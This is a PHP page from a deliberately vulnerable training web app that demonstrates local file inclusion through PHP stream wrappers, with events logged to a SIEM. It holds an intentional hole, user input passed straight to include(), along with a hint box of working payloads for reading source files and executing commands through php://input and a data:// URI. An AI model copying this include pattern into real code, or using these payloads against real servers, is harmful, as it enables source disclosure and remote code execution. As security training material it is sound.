<?php
session_start();
if (!isset($_SESSION['user_id'])) { header('Location: /vulnapp/login.php'); exit; }
require_once '../includes/db.php';
$page_title = 'PHP Wrappers';
include '../includes/header.php';
$content='';
if(isset($_GET['file'])){
    $file=$_GET['file'];
    ob_start();
    @include($file);  // VULNERABLE include()
    $content=ob_get_clean();
    if(empty($content)) $content=@file_get_contents($file);
    siem_log($conn,'CRITICAL','LFI_WRAPPER',"PHP wrapper LFI: $file",$file);
}
?>
<div class="container">
<div class="page-title">📂 LFI — PHP Wrappers</div>
<div class="page-desc">ID: fi-04 | CRITICAL — include() with PHP stream wrappers</div>
<div class="grid-2">
<div class="card">
  <div class="card-title">🔧 PHP Wrapper Test</div>
  <form method="GET">
    <div class="form-group"><label>File / Wrapper</label><input type="text" name="file" value="<?php echo htmlspecialchars($_GET['file']??'php://filter/read=convert.base64-encode/resource=../login.php'); ?>"></div>
    <button type="submit" class="btn btn-danger">Include</button>
  </form>
  <?php if($content): ?><div class="terminal" style="margin-top:10px;"><?php echo htmlspecialchars($content); ?></div><?php endif; ?>
</div>
<div class="card">
  <div class="card-title">💡 PHP Wrapper Payloads</div>
  <div class="hint-box hint-danger"><div class="hint-title">⚡ Wrappers</div>
  Read source: <code>php://filter/read=convert.base64-encode/resource=../index.php</code><br>
  Rot13: <code>php://filter/read=string.rot13/resource=../login.php</code><br>
  Input exec: <code>php://input</code> + POST: <code>&lt;?php system('id'); ?&gt;</code><br>
  Data RCE: <code>data://text/plain;base64,PD9waHAgc3lzdGVtKCdpZCcpOz8+</code>
  </div>
</div>
</div>
</div>
<?php include '../includes/footer.php'; ?>
